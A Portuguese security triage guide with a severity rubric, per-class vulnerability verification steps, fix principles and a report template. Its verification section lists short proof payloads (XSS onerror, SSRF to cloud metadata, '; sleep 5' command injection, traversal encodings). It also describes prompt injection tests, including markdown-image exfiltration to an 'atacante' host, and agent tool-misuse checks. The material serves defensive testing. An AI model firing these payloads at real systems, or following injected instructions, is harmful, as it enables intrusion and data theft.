# Triagem: verificar, classificar, corrigir, reportar

## 1. Rubrica de severidade

Some os pontos e mapeie. Use CVSS 4.0 se a organização exigir; esta rubrica serve para decidir rápido e de forma consistente.

| Fator | 0 | 1 | 2 | 3 |
| --- | --- | --- | --- | --- |
| Impacto | nenhum dado/ação relevante | dado interno não sensível | PII, dado de outro usuário, ação em nome de outro | RCE, admin, dado financeiro em massa, todos os tenants |
| Explorabilidade | precisa de acesso físico ou condição improvável | precisa de conta privilegiada ou interação complexa da vítima | precisa de conta comum ou um clique | anônimo, sem interação, automatizável |
| Exposição | só ambiente isolado | rede interna/VPN | internet, atrás de autenticação | internet, público |

- **Crítica**: 8–9, ou qualquer RCE/SQLi/bypass de autenticação/segredo de produção exposto na internet.
- **Alta**: 6–7, ou IDOR com PII, SSRF para metadata, XSS armazenado em área autenticada.
- **Média**: 4–5.
- **Baixa**: 2–3.
- **Informativa**: 0–1 ou ausência de defesa em profundidade sem vetor demonstrado (ex.: header ausente sem XSS).

Agravantes: dado de cartão, saúde, CPF em massa; multi-tenant; CVE no CISA KEV; exploração já observada em logs; **explorável em escala ou encadeável por agente autônomo** (ex.: enumeração, lógica de negócio ou bypass de WAF por mutação iterativa).
Atenuantes: controle compensatório verificado (não presumido); feature desligada em produção.

## 2. Verificação por classe (confirme antes de reportar)

**IDOR/BOLA (CWE-639/862)**: duas contas, A e B. Com a sessão de A, requisite o recurso de B trocando o ID. Teste também PUT/PATCH/DELETE e IDs em body, header e query. Falso positivo: recurso realmente público ou ID que retorna 404 para ambos.

**SQL injection (CWE-89)**: procure concatenação/interpolação em query (`f"...{x}"`, `+`, `format`, `${}` em SQL cru). ORM com `raw()`, `extra()`, `text()` também conta. Prova: payload booleano ou de tempo em ambiente de teste. Falso positivo: valor vem de constante ou de allowlist fechada.

**XSS (CWE-79)**: siga o dado do usuário até a saída. Sinks: `innerHTML`, `outerHTML`, `document.write`, `dangerouslySetInnerHTML`, `v-html`, `|safe`, `{% autoescape off %}`, `href="javascript:"`. Prova: `<img src=x onerror=alert(document.domain)>` executa. Falso positivo: framework escapa por padrão e não há bypass.

**SSRF (CWE-918)**: qualquer fetch/HTTP client com URL vinda do usuário (webhooks de saída/callbacks, import por URL, preview de link, PDF generator). Teste `http://169.254.169.254/`, `http://localhost`, IP decimal/IPv6, DNS rebinding, redirect para interno. Falso positivo: allowlist de host ou bloqueio de IPs privados validado no momento da conexão após resolução DNS.

**CSRF (CWE-352)**: ação que muda estado aceita cookie de sessão sem token e com SameSite=None, ou via GET. Falso positivo: API só com header Authorization (não cookie).

**Autenticação / força bruta / anti-automação (CWE-307)**: 50+ tentativas erradas seguidas sem bloqueio, atraso ou desafio comportamental. Verifique também reset, OTP e cadastro. Teste se `X-Forwarded-For` ou troca de IP mantendo a mesma conta/fingerprint contorna a contagem, e se o único obstáculo é um CAPTCHA clássico (facilmente resolvido por LLM multimodal).

**Enumeração de usuário**: compare mensagem, status e tempo de resposta para usuário existente e inexistente em login, cadastro e reset.

**JWT (CWE-347)**: `alg: none`, troca RS256→HS256 com a chave pública, assinatura não verificada, `exp` ignorado, `kid`/`jku` controlável.

**Segredo exposto (CWE-798)**: busque com gitleaks/trufflehog no histórico. Verifique se é válido sem usá-lo de forma danosa (ex.: chamada de identidade `whoami`). Reporte mascarado. Sempre recomende rotação.

**Bucket/dataset público**: GCS `allUsers`/`allAuthenticatedUsers` no IAM do bucket; BigQuery idem no dataset. Teste acesso anônimo a um objeto e à listagem.

**Upload (CWE-434)**: envie arquivo com extensão permitida e conteúdo executável (polyglot), SVG com script, nome `../../x`, zip com `../`, zip bomb pequeno. Veja se é servido do mesmo domínio e com qual Content-Type.

**Deserialização (CWE-502)**: `pickle.loads`, `yaml.load` sem SafeLoader, `ObjectInputStream`, `BinaryFormatter`, `unserialize` com dado externo.

**Path traversal (CWE-22)**: `open(base + user_input)`, `send_file`, `res.sendFile` com caminho do usuário. Teste `../`, encodings (`%2e%2e%2f`, `..%252f`), caminho absoluto.

**Command injection (CWE-78/77)**: `subprocess(..., shell=True)`, `os.system`, `exec`, `Runtime.exec` com string montada. Prova: `; sleep 5`.

**Request smuggling / cache**: ver PortSwigger (CL.TE, TE.CL, TE.0, H2.CL). Cache deception: `/conta/perfil.css` retorna dado autenticado e é cacheado.

**Race condition (CWE-362)**: dispare 20–50 requisições paralelas no mesmo instante (single-packet attack) em cupom, saque, voto, limite.

**Mass assignment (CWE-915)**: adicione `role`, `is_admin`, `tenant_id`, `balance`, `verified` ao body de criação/atualização.

**Prompt injection e exfiltração (LLM01/LLM10)**: insira instrução em documento/página/e-mail que o modelo vai ler; veja se ele executa ferramenta, revela contexto oculto, muda a resposta ou renderiza imagem/link externo (`![x](https://atacante/?d=...)`) para exfiltrar dados. Teste a saída do modelo como entrada (XSS/SQL via saída).

**RAG ACL bypass (LLM02/LLM09)**: com duas contas/tenants A e B, indexe um documento restrito a B e faça A consultar termos específicos dele via chat/busca semântica. Confirme se o filtro de permissão é aplicado *antes* ou *na* consulta vetorial, não só no prompt.

**Excessive agency / Tool misuse / MCP poisoning (LLM03/ASI02/ASI04/ASI10)**: verifique se o agente consegue invocar ferramentas destrutivas/externas sem validação determinística de parâmetros (ex.: enviar e-mail para domínio arbitrário, chamar URL interna via SSRF) ou se consome servidores MCP externos sem pinning de schema/descrição (suscetível a *rug pull*) e sem limite de iterações/kill switch.

**Configuração de debug**: `DEBUG=True`, `/actuator/env`, `/.git/HEAD`, `/.env`, `/swagger`, `/graphql` com introspection ou *field suggestions* ativos, gRPC reflection ativa, stack trace em 500.

**APIs (GraphQL / M2M / Content-Type)**: em GraphQL, teste *batching*/aliases (100+ chamadas numa requisição para burlar rate limit) e *field suggestions* para reconstruir o schema. Em microsserviços, tente injetar `X-User-Id`, `X-Tenant-Id` ou `X-Forwarded-User` direto no backend/gateway. Em endpoints JSON, envie `Content-Type: text/plain` para verificar bypass de preflight CORS/CSRF.

**Financeiro / Ledger / Antifraude (Perfil B/C)**: tente alterar valor ou destinatário entre a etapa de autorização e a efetivação; tente usar crédito pendente/não liquidado; teste edição direta de saldo via endpoint admin/API; simule indisponibilidade do motor antifraude para confirmar *fail-closed* em operações críticas; tente registrar novo dispositivo alterando apenas o device ID no cliente.

## 3. Princípios de correção

- Corrija a classe, não a instância: se um endpoint tem IDOR, procure o mesmo padrão em todos.
- Controle no servidor, na camada confiável; validação no front é UX.
- Prefira allowlist a denylist; parametrização a escape; biblioteca madura a implementação própria.
- Fail closed: erro na checagem nega.
- Defesa em profundidade é complemento, não substituto (WAF não corrige SQLi).
- Segredo exposto: rotacione primeiro, limpe o histórico depois.
- Todo fix com teste de regressão que falha antes e passa depois.

## 4. Modelo de relatório por achado

```
Título: <classe> em <componente/endpoint>
Severidade: <Crítica|Alta|Média|Baixa|Info> (impacto X, explorabilidade Y, exposição Z)
Classificação: OWASP A0x:2025 · CWE-NNN · ASVS x.y.z [· API/LLM/MASVS se aplicável]
Status: Confirmado | Suspeita (falta: ...)
Onde: <arquivo:linha | método + URL | recurso de nuvem>
Evidência: <request/response mínimos ou trecho de código, com segredos e PII mascarados>
Impacto: <o que um atacante consegue, em uma ou duas frases concretas>
Pré-condições: <conta necessária, interação, rede>
Correção recomendada: <controle específico + exemplo curto>
Verificação: <teste de regressão ou passo de reteste>
Referências: <links OWASP/CWE/cheat sheet>
```

## 5. Falsos positivos comuns de scanner

- Header de segurança ausente em endpoint que só serve JSON/API (CSP, X-Frame-Options têm pouco efeito).
- "Versão vulnerável" detectada por banner, sem a função vulnerável no caminho de execução; confirme reachability.
- CVE em dependência de desenvolvimento/teste que não vai para produção.
- "Cookie sem HttpOnly" em cookie que não é de sessão e precisa ser lido por JS (ex.: token CSRF double-submit).
- "SQL injection" por erro 500 genérico sem diferença de comportamento reproduzível.
- Segredo em arquivo de exemplo/fixture com valor fictício (confira se é válido antes de classificar).
- Reporte mesmo assim como Informativo quando a defesa em profundidade estiver ausente; só não infle a severidade.
